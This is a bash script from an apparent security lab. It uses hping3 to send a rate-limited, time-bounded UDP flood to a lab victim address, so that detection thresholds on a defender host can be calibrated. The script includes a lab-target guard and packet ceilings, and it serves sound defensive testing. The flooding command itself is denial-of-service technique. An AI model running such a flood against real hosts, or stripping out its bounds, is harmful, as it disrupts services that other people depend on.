#!/usr/bin/env bash
# UDP flood from the Attacker against a lab Victim, for threshold calibration.
#
# Sends UDP packets from this host's real source IP (no spoofing), bounded by
# --duration and rate-limited by --rate, so it stays inside the virtual switch.
#
# Usage:
#   sudo ./udp_flood.sh [--target IP] [--port N] [--rate PPS] [--duration SEC]
#
#   --target    lab Victim IP        (default 192.168.56.20)
#   --port      destination port     (default 53)
#   --rate      packets per second   (default 3000)
#   --duration  seconds to run       (default 10)

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=common.sh
source "$HERE/common.sh"

TARGET="$LAB_VICTIM_DEFAULT"
PORT=53
RATE=3000
DURATION=10

while [[ $# -gt 0 ]]; do
    case "$1" in
        --target)   req2 "$@"; TARGET="$2"; shift 2 ;;
        --port)     req2 "$@"; PORT="$2"; shift 2 ;;
        --rate)     req2 "$@"; RATE="$2"; shift 2 ;;
        --duration) req2 "$@"; DURATION="$2"; shift 2 ;;
        -h|--help)  grep '^#' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
        *) die "unknown option '$1' (try --help)" ;;
    esac
done

need_root
require_cmd hping3
lab_guard "$TARGET"

# Validate rate/duration and set INTERVAL_US + COUNT. Two independent bounds:
# --duration (timeout) and a hard packet ceiling (-c rate*duration). Whichever
# is hit first stops the run.
validate_flood_bounds "$RATE" "$DURATION"
info "UDP flood: $TARGET:$PORT, ~${RATE} pkt/s for ${DURATION}s (<= ${COUNT} packets)"
timeout "$DURATION" hping3 --udp -p "$PORT" -i "u${INTERVAL_US}" -c "$COUNT" "$TARGET" || true

info "done. Capture is on the Defender; see scripts/attacks/capture.sh."
